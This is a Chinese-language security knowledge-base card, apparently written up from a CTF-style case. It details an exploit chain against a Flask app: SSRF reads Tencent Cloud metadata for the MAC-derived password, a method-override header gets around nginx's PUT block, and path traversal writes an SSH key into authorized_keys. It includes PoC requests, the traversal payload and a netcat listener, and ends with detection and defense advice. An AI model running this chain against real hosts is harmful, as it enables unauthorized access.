---
id: web-generic-ssrf-tencent-metadata-mac-uuid-getnode-put-override-authorized-keys
title: Flask SSRF 读腾讯云实例元数据取 MAC 反推 uuid.getnode 密码，X-HTTP-Method-Override 头设 PUT 绕过 nginx 禁 PUT，urllib.unquote 加 os.path.join 路径穿越写 .ssh/authorized_keys 登 SSH
type: scenario
domain: web
path: web/generic/ssrf
technique: tencent-metadata-mac-uuid-getnode-method-override-put-traversal-authorized-keys
tags:
- web
- ssrf
- cloud-metadata
- tencent-cloud
- uuid-getnode
- method-override
- put
- path-traversal
- authorized-keys
- flask
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T22:58:59+08:00'
  notes: '已对照原文与图 01-07 核对：index 路由 url[:4]!=''http'' 校验与 requests.get(url,timeout=10) 回显（图 02）、IP 归属腾讯云（图 03）、腾讯云元数据 macs 文档示例（图 04）、回显 52:54:00:48:c8:73/（图 05）、upload_file 的 name/pwd 校验 pwd==str(uuid.getnode()) 与 urllib.unquote+os.path.join 落盘（图 01）、POST /upload/assasd + Cookie + X-HTTP-Method-Override: PUT 返回 1（图 06）、MAC 十六进制转 90520735500403、登录后 shell 与 nc -lvv 8881（图 07）均与原文/截图一致。原文未明确写出穿越 payload 的编码串，PoC 中的 ../ 相对路径为按 upload_folder 层级的还原示例，已注明按实际层级调整。未实测利用'
url: /docs/web/generic/ssrf/web-generic-ssrf-tencent-metadata-mac-uuid-getnode-put-override-authorized-keys/
draft: false
kb_aliases:
- metadata.tencentyun.com macs 取 MAC
- MAC 十六进制转 int 当 uuid.getnode 密码
- X-HTTP-Method-Override PUT 绕过 nginx 禁用 PUT
- urllib.unquote 文件名路径穿越写 authorized_keys
- Flask upload PUT 路由鉴权绕过
- 云元数据 SSRF 拿实例 MAC 冒充口令
---

## 一句话结论

一个只校验 `url[:4] == "http"` 的 Flask 首页存在 SSRF：请求腾讯云实例元数据 `http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs` 拿到实例 MAC（如 52:54:00:48:c8:73）；把 MAC 的十六进制转整数（90520735500403）就是后端 `str(uuid.getnode())` 的口令（配 cookie `name=<user>` 通过 `/upload/<filename>` 的 PUT 鉴权）；nginx 禁用了 PUT 方法时用 `POST` + `X-HTTP-Method-Override: PUT` 绕过；该路由 `urllib.unquote(filename)` 后 `os.path.join(UPLOAD_FOLDER, filename)` 直接落盘，filename 带 URL 编码的 `../` 可路径穿越写 `/home/<user>/.ssh/authorized_keys`，写入公钥后 SSH 登录拿 shell。

## 原理

- **回显 SSRF**：index 路由取 `request.args.get('url','')`，仅判断 `if "http" != url[:4]: return "hacker"` 就 `requests.get(url, timeout=10)` 并把 `response.text` 原样返回——可请求任意 http(s) URL，包括内网与云厂商元数据地址。
- **认出云厂商**：对目标 IP 做归属查询显示为腾讯云（原文图 03）；腾讯云 CVM 元数据文档给出获取网卡 MAC 的接口 `curl http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs/`（返回如 `52:54:00:BF:B3:51/`，原文图 04）。
- **读 MAC**：`/?url=http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs` 回显 `52:54:00:48:c8:73/`（原文图 05，去掉尾部斜杠）。
- **MAC 即口令**：upload 路由鉴权 `if name != '<user>' or pwd != str(uuid.getnode()): return "0"`。Python 的 `uuid.getnode()` 返回本机 48 位 MAC 的整数表示，把 `52:54:00:48:c8:73` 按十六进制转整数得 `90520735500403` → 带 cookie `name=<user>; pwd=90520735500403` 即通过。
- **PUT 绕过**：`@app.route('/upload/<filename>', methods=['PUT'])`，而前置 nginx 禁用了 PUT 方法——用 `POST` 并加请求头 `X-HTTP-Method-Override: PUT`（原文图 06：`POST /upload/assasd` + `Cookie: name=<user>; pwd=90520735500403` + `X-HTTP-Method-Override: PUT` → 200 响应体 `1`）。即网关层看到的 POST 被放行，后端按覆盖头把方法当作 PUT 命中路由。
- **路径穿越写文件**：`filename = urllib.unquote(filename)` 后 `os.path.join(app.config['UPLOAD_FOLDER'], filename)` 直接 `open(..., 'w')` 写入 `request.get_data(as_text=True)`。把 filename 设为 URL 编码的 `../` 穿越路径，unquote 解码后再 join 即落到上传目录之外——原文写到 `/home/<user>/.ssh/authorized_keys` 写入自己的公钥（原文图 07 为登录后的 <user>@<host> shell）。
- **为什么成立**：SSRF 能读实例元数据 → 元数据里的 MAC 恰是 `uuid.getnode()` 的取值（把 MAC 当口令）→ nginx 层禁 PUT 但后端接受方法覆盖头 → 上传路由无路径规范化。四个薄弱点串成「SSRF 拿口令 → 鉴权绕过 → 任意文件写 → SSH 公钥登录」。

## 触发条件

- 目标位于腾讯云 CVM（`metadata.tencentyun.com` 可达）；其它云厂商需换对应元数据路径（如 169.254.169.254）。
- 存在回显型 SSRF，且仅做前缀/弱校验（本例 `url[:4] == 'http'`）。
- 应用把 `uuid.getnode()`（MAC 整数）或 MAC 本身当鉴权口令/密钥。
- nginx 禁 PUT，但后端/中间件识别 `X-HTTP-Method-Override` 并据此改方法（原文环境实测有效；纯 nginx 默认不转换方法）。
- 上传文件名经 unquote 后直接 os.path.join 落盘，无 `../`/规范化过滤；目标用户 `.ssh/authorized_keys` 可写且 SSH 公钥登录开放。

## 利用步骤

1. `GET /?url=http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs` → 回显 `52:54:00:48:c8:73/`。
2. 去尾斜杠后把 MAC 十六进制转整数：`int('52540048c873', 16) = 90520735500403`。
3. 发 `POST /upload/<URL 编码的穿越路径>`，头带 `Cookie: name=<user>; pwd=90520735500403` 与 `X-HTTP-Method-Override: PUT`，请求体为攻击者 SSH 公钥。
4. filename 用 URL 编码的 `..%2f..%2fhome%2f<user>%2f.ssh%2fauthorized_keys` 一类相对路径（`urllib.unquote` 后为 `../../home/<user>/.ssh/authorized_keys`）；穿越层数按 UPLOAD_FOLDER 实际层级调整。
5. `ssh -i <私钥> <user>@<target>` 登录（原文图 07 得到 <user>@<host> 的 shell，并用 `nc -lvv 8881` 做反连监听）。

## PoC

```http
GET /?url=http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs HTTP/1.1
Host: <target>
```

```text
52:54:00:48:c8:73/
```

```python
>>> int('52540048c873', 16)
90520735500403
```

```http
POST /upload/..%2f..%2fhome%2f<user>%2f.ssh%2fauthorized_keys HTTP/1.1
Host: <target>
Cookie: name=<user>; pwd=90520735500403
X-HTTP-Method-Override: PUT
Connection: close

ssh-rsa AAAAB3NzaC1yc2E... <attacker public key>
```

```bash
ssh -i id_rsa <user>@<target>
```

说明：`upload_file` 用 `request.get_data(as_text=True)` 取 body 写入文件；穿越路径置于 URL path 的 `<filename>` 段（Flask 默认解码一次，再经 `urllib.unquote` 解码）。

## 变体与关联

- **同族云元数据 SSRF**：[[web-generic-ssrf-cloud-metadata]]（通用 SSRF 读云元数据）、[[web-generic-ssrf-clickhouse-url-s3-hdfs-cloud-metadata]]、[[cloud-metadata-ssrf-imdsv1-iam-credential]]、[[cloud-metadata-ueditor-catchimage-aliyun-ram-credential]] 等——多数打临时凭证；本卡是拿实例 MAC 当鉴权口令。
- **uuid.getnode() 当密钥**：与 [[web-python-framework-flask-secret-key-getnode-prng-predict]]、[[web-python-framework-werkzeug-debug-pin-forgery]] 同源（uuid.getnode 返回 MAC 整数，可被离线推算/直接读取）。
- **方法覆盖绕过**：[[web-generic-auth-resource-api-method-authorization-inconsistency]]、[[web-java-framework-shiro-http-method-waf-bypass]]（X-HTTP-Method-Override 令各层看到的方法不一致）。
- **路径穿越写**：上传路由 unquote + os.path.join 未规范化，同类文件上传穿越写可见 web/generic/file-upload 相关卡。
- **边界**：需腾讯云环境（其它云换元数据 URL）；方法覆盖是否生效依赖后端框架/中间件；MAC 在网络命名空间内可能与其他网卡不同，需以元数据返回的为准。

## 检测与防御

- **SSRF 防护**：服务端出站禁止访问元数据地址/内网网段（域名黑名单 + 解析后 IP 校验），只允许白名单目标；响应不回显原始内容。
- **别用 MAC 当口令**：鉴权口令/密钥不要取 `uuid.getnode()`、MAC 等可预测值；使用高熵随机密钥。
- **方法校验一致**：nginx 与后端统一校验 HTTP 方法，后端不信任 `X-HTTP-Method-Override` 覆盖方法（或网关剥离该头）；PUT 路由加鉴权与 CSRF/来源校验。
- **文件写安全**：上传文件名做 `os.path.basename`/白名单，禁止 unquote 后直接与目录拼接；上传目录与系统目录隔离、不可遍历；`.ssh/authorized_keys` 保护。
- **检测**：对 `metadata.tencentyun.com`、`/latest/meta-data` 的出站请求；对 `/upload/` 的 POST 携带 `X-HTTP-Method-Override`；上传路径含 `%2f`、`..`；对 `.ssh` 目录的写入与随后 SSH 登录。
